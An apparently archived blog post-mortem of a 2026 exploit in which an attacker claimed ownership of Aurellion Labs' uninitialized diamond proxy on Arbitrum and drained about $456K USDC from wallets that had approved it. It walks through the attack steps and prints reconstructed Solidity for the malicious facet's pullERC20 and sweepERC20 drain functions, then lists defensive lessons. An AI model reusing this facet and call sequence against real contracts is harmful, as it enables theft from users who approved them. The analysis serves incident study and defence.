# How $456K Walked Out of Aurellion Labs Through a Door Nobody Locked

- **Source URL:** https://medium.com/@0xFlare/how-456k-walked-out-of-aurellion-labs-through-a-door-nobody-locked-62823c4ca6a6?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260710130032/https://medium.com/@0xFlare/how-456k-walked-out-of-aurellion-labs-through-a-door-nobody-locked-62823c4ca6a6
- **Fetched:** 2026-12-14
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/13549 (id 13549)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# How $456K Walked Out of Aurellion Labs Through a Door Nobody Locked

## Anatomy of an uninitialized Diamond Proxy exploit on Arbitrum

## TL;DR

On May 12, 2026, an attacker drained **$456,442 USDC** from Aurellion Labs’ diamond proxy on Arbitrum. The diamond had an owner. It just never bothered to mark itself as *initialized*. So the attacker walked up, called `initialize()`, became the owner, hot-swapped in a malicious facet, and drained every wallet that had ever approved the contract.

One missing flag. Half a million dollars.

## The Cast

Role Address 🎯 Victim diamond `0x0adc63e71b035d5c7fdb1b4593999fa1f296f1b2` 🦹 Attacker EOA `0x9f49591a3bf95b49cd8d9477b4481ce9da68d5ca` 🧪 Exploit contract `0x4d7759e69cc973d338a1ea2fdb125c2b818f4d7e` ☠️ Malicious facet `0x8e31A0be6b02098939167E4392064136AB5C738D` 📜 Exploit tx `0x19cbafae517791e7e73403313d70440abf60558350e419df05c04f816998fe0a`

Timestamp: **2026–05–12 10:04:11 UTC**

## The Bug in One Sentence

The diamond’s owner slot was filled, but the OpenZeppelin-style `_initialized` version slot at the top of `0xf0c57e…` was still `0` — so `initialize(address)` was still callable, by anyone, forever.

In other words: the contract had an owner, but didn’t *know* it had one.

## How That Even Happens

Diamond proxies have a footgun most teams understand and still trip over: **facet constructors don’t initialize proxy storage.** All security-critical setup has to flow through the diamond itself, or the initializer has to be explicitly disabled.

Aurellion’s deployment looked something like this:

```
// What they did
owner = deployer;
```
```
// What they forgot
_initializeOwner(deployer);  // or
_disableInitializers();
```
So the state ended up contradictory:

- `owner` slot → ✅ already set to `0x1866…7698`
- `_initialized` version slot → ❌ still `0`

A second “first initialization” was still on the table. The attacker found the table.

The relevant SafeOwnable facet had a totally standard initializer:

```
function initialize(address initialOwner) external initializer {
    _transferOwnership(initialOwner);
}
```
Perfectly safe — *if* it gets consumed during deployment. It didn’t.

## The Exploit, Step by Step

**1. Deploy the exploit contract.** Attacker deploys `0x4d7759…4d7e`. Its constructor also deploys the malicious facet at `0x8e31A0…738D`.

**2. Steal ownership.** The exploit contract calls `initialize(attackerContract)` on the diamond. The version slot was `0`, so the call sails through. Logs emit:

```
OwnershipTransferred(0x1866…7698, 0x4d7759…4d7e)
Initialized(1)
```
Ownership has now moved from the legitimate owner to the attacker contract.

**3. Inject the malicious facet.** As the new owner, the attacker calls `diamondCut`, wiring two selectors to the malicious facet:

Selector Function `0xe4e832fe` `pullERC20(address,address,uint256)` `0x582515c7` `sweepERC20(address,address)`

**4. Drain approved wallets.** The attacker calls `pullERC20` for each wallet that had previously approved the diamond as a USDC spender. Because the call runs via `delegatecall`, `address(this)` inside the malicious code resolves to the **victim diamond** — so funds land in the diamond first:

- `450,999.723188 USDC` from `0x2e9335…6048`
- `3.000000 USDC` from `0xa90714…589a`
- `1.281433 USDC` from `0xeced2d…793e`

**5. Sweep.** `sweepERC20` ships the diamond's full USDC balance to the attacker contract.

**6. Cash out.** The exploit contract forwards `456,442.536622 USDC` to the attacker EOA.

Public reports rounded this to “\~$455K.” The on-chain receipts say $456,442.54.

## The Reconstructed Malicious Facet

The facet wasn’t verified on Sourcify, but its runtime bytecode reconstructs cleanly:

```
contract MaliciousFacet {
    function pullERC20(address token, address from, uint256 amount) external {
        (bool ok, bytes memory ret) = token.call(
            abi.encodeWithSelector(
                0x23b872dd, // transferFrom(address,address,uint256)
                from,
                address(this),
                amount
            )
        );
        require(ok && (ret.length == 0 || abi.decode(ret, (bool))), "pull transfer failed");
    }
```
```
    function sweepERC20(address token, address to) external {
        (bool okBalance, bytes memory balRet) = token.staticcall(
            abi.encodeWithSelector(
                0x70a08231, // balanceOf(address)
                address(this)
            )
        );
        uint256 bal = abi.decode(balRet, (uint256));
        (bool ok, bytes memory ret) = token.call(
            abi.encodeWithSelector(
                0xa9059cbb, // transfer(address,uint256)
                to,
                bal
            )
        );
        require(ok && (ret.length == 0 || abi.decode(ret, (bool))), "sweep transfer failed");
    }
}
```
The trick the `delegatecall` context enables is subtle but devastating: `address(this)` in the facet code resolves to the diamond, so `transferFrom` pulls from approved wallets into the diamond, and `balanceOf(address(this))` reads the diamond's own balance. The diamond becomes both the destination and the source.

## Why This Keeps Happening

Three patterns show up over and over in diamond/proxy post-mortems. All three show up here:

1. **Constructor logic doesn’t apply to proxies.** Facet constructors run on the facet, not the diamond. Anything stored in facet storage via a constructor is invisible to the diamond.
2. **Owner-set ≠ initialized.** A populated `owner` slot doesn't flip the `_initialized` flag. Tools that check ownership don't catch this. Static analyzers often miss it.
3. **No** **_disableInitializers()**
 **in the facet.** This single line in the facet's constructor would have killed the entire attack class.

## Takeaways for Anyone Shipping a Diamond

- **Treat** **initialize()**
 **like a one-shot weapon.** Either use it, or disable it. Never deploy a state where it's still loaded.
- **Audit storage slots directly.** Don’t trust function-level checks. Read the `_initialized` version slot in the proxy after deployment and assert it's non-zero.
- **Add a post-deployment script** that calls `initialize()` itself and expects a revert. If it doesn't revert, you don't have a contract — you have a wallet anyone can claim.
- **Beware of** **delegatecall**
 **semantics in facets.** Anything that uses `address(this)` operates on the diamond. If an attacker controls the facet bytecode, they control the diamond's relationship with every approved token.
- **Approvals outlive contracts.** Every wallet that ever approved this diamond for unlimited USDC was at risk the second ownership flipped. Front-end UX that asks for `type(uint256).max` approvals is a slow-burning fuse.

## Closing Thought

The Aurellion exploit isn’t sophisticated. There’s no novel cryptography, no MEV gymnastics, no clever reentrancy. It’s a deployment script that skipped one function call, and a checklist that didn’t include “verify the contract refuses to be re-initialized.”

The most expensive bugs in Web3 keep being the boring ones.

*Tx hash, addresses, and transfer amounts in this post are all verifiable on Arbiscan. Nothing here is speculative — it’s all in the logs.*
